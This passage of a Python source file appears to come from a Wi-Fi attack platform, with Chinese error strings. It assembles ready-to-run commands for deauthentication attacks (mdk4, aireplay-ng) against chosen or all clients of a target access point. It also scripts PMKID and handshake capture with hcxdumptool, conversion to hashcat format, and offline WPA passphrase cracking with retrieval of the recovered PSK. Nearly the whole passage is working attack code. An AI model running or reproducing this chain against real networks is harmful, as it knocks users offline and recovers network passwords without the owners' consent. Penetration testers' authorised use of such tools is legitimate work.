    # platform-complete-v1: -s caps deauth rate (pps).
    cmd = ["mdk4", iface, "d", "-B", bssid, "-c", str(channel),
           "-s", "50"]
    sts = [s.upper() for s in (stations or []) if s]
    if len(sts) == 1:
        cmd += ["-S", sts[0]]
    elif len(sts) > 1:
        if not clients_file:
            raise ValueError("mdk4 多设备 deauth 需要先写 clients 文件")
        cmd += ["-b", clients_file]
    return cmd


def write_deauth_clients_file(stations: list[str], path: str) -> str:
    """Write one client MAC per line for mdk4 -b. Pure file write;
    the caller owns the path (evidence dir / /tmp scratch)."""
    macs = [s.strip().upper() for s in stations if s and s.strip()]
    if not macs:
        raise ValueError("写 deauth 客户端文件需要至少一个 MAC")
    with open(path, "w", encoding="utf-8") as fh:
        fh.write("\n".join(macs) + "\n")
    return path


def resolve_deauth_backend(requested: str) -> tuple[str, str]:
    """Pick the deauth backend actually used. Never fails the chain
    for a missing mdk4 — it falls back to aireplay-ng with a note.
    'auto' prefers mdk4 when present (Airgorah's more aggressive
    backend), else aireplay-ng. aireplay-ng itself missing is a
    hard error: it is the baseline the platform ships with."""
    req = (requested or "aireplay-ng").strip()
    if req not in DEAUTH_BACKENDS + ("auto",):
        raise ValueError(f"未知 deauth 后端：{requested}")
    if req == "auto":
        if deauth_backend_available("mdk4")[0]:
            return "mdk4", "自动选了 mdk4（在场）"
        return "aireplay-ng", "自动选了 aireplay-ng（mdk4 未装）"
    if req == "mdk4" and not deauth_backend_available("mdk4")[0]:
        return "aireplay-ng", "mdk4 未装，已回落 aireplay-ng"
    if req == "aireplay-ng" and not deauth_backend_available("aireplay-ng")[0]:
        raise ValueError("aireplay-ng 未装：deauth 做不了")
    return req, f"{req} 可用"


def deauth_commands(backend: str, bssid: str, channel: str,
                    stations: list[str] | None = None,
                    clients_file: str | None = None,
                    iface: str = MONITOR_IFACE) -> list[list[str]]:
    """Deauth as a list of commands to run in order.

    aireplay-ng takes one client per run, so several selected
    stations become one command each; mdk4 takes the whole set
    in one run (-S for one station, -b file for several).
    stations None/empty = broadcast (all clients)."""
    if backend == "mdk4":
        return [mdk4_deauth_command(bssid, channel, stations,
                                    clients_file, iface)]
    sts = [s.upper() for s in (stations or []) if s]
    if not sts:
        return [deauth_command(bssid, iface)]
    return [deauth_station_command(bssid, mac, iface) for mac in sts]


def hashcat_command(hc22000_path: str, wordlist: str = WORDLIST,
                    session: str = "") -> list[str]:
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("hashcat -m 22000 需要 .hc22000 文件，不是 .cap")
    cmd = HASHCAT_CMD + [hc22000_path, wordlist, "-w", "3",
                         "--status", "--status-timer=10"]
    if session:
        cmd += ["--session", session]
    return cmd


def hashcat_show_command(hc22000_path: str) -> list[str]:
    """`hashcat --show`: re-print already-cracked `hash:password`
    pairs for this hash file from the potfile.

    Needed because a second run on an already-cracked hash shows
    Recovered 1/1 at once (potfile hit) without re-printing the
    cracked line in its live output — the live parser then sees
    'cracked' but no PSK. --show is the documented retrieval for
    that case. Its output contains the PSK, so callers must feed
    it through a discarding log callback, never the GUI log.
    """
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("hashcat --show 需要 .hc22000 文件，不是 .cap")
    return HASHCAT_CMD + [hc22000_path, "--show"]


def hcxpcapngtool_convert_command(input_path: str, hc22000_path: str) -> list[str]:
    """Shared .cap/.pcapng -> .hc22000 conversion (hcxpcapngtool).

    The handshake chain used to inline this command while the
    PMKID chain used pmkid_convert_command — two spellings of the
    same tool call. Both go through here now; pmkid_convert_command
    keeps its .pcapng-only guard on top.
    """
    if not input_path.endswith((".cap", ".pcap", ".pcapng")):
        raise ValueError("hcxpcapngtool 转换需要 .cap / .pcapng 文件")
    if not hc22000_path.endswith(".hc22000"):
        raise ValueError("转换输出需要 .hc22000 文件")
    return ["hcxpcapngtool", "-o", hc22000_path, input_path]


def pmkid_tools_present() -> tuple[bool, str]:
    """Check hcxdumptool + hcxpcapngtool (PMKID chain, v0.2)."""
    missing = [t for t in ("hcxdumptool", "hcxpcapngtool") if not shutil.which(t)]
    if missing:
        return False, "PMKID 工具缺失：" + "、".join(missing) + " 未装"
    return True, "hcxdumptool + hcxpcapngtool 可用"


def pmkid_channel_arg(channel) -> str:
    """platform-complete-v1: hcxdumptool -c takes a digit channel
    or a frequency in MHz (>1000 = frequency); the manpage
    recommends frequency on 5GHz because channel numbers are not
    unique there. Band suffixes (6b/36a) are airodump syntax and
    hcxdumptool rejects them — verified against the manpage
    2026-12-14."""
    ch = int(channel)
    if ch == 14:
        return "2484"
    if ch <= 13:
        return str(2407 + 5 * ch)
    return str(5000 + 5 * ch)


def pmkid_capture_command(channel: str, prefix: str,
                          iface: str = PMKID_IFACE,
                          filter_file: str = "") -> list[str]:
    """hcxdumptool capture on the PHYSICAL card, target-filtered.

    platform-complete-v1: --filterlist_ap + --filtermode=2 limits
    capture to the locked BSSID (file written by caller, one MAC
    per line); channel is given as frequency MHz. 7.x syntax:
    --rds=1 and -w (not v6 --enable_status/-o)."""
    cmd = ["hcxdumptool", "-i", iface,
           "-c", pmkid_channel_arg(channel),
           "--rds=1", "-w", prefix + ".pcapng"]
    if filter_file:
        cmd += [f"--filterlist_ap={filter_file}", "--filtermode=2"]
    return cmd


def pmkid_convert_command(pcapng_path: str, hc22000_path: str) -> list[str]:
    if not pcapng_path.endswith(".pcapng"):
        raise ValueError("PMKID 转换需要 .pcapng 文件")
    return hcxpcapngtool_convert_command(pcapng_path, hc22000_path)
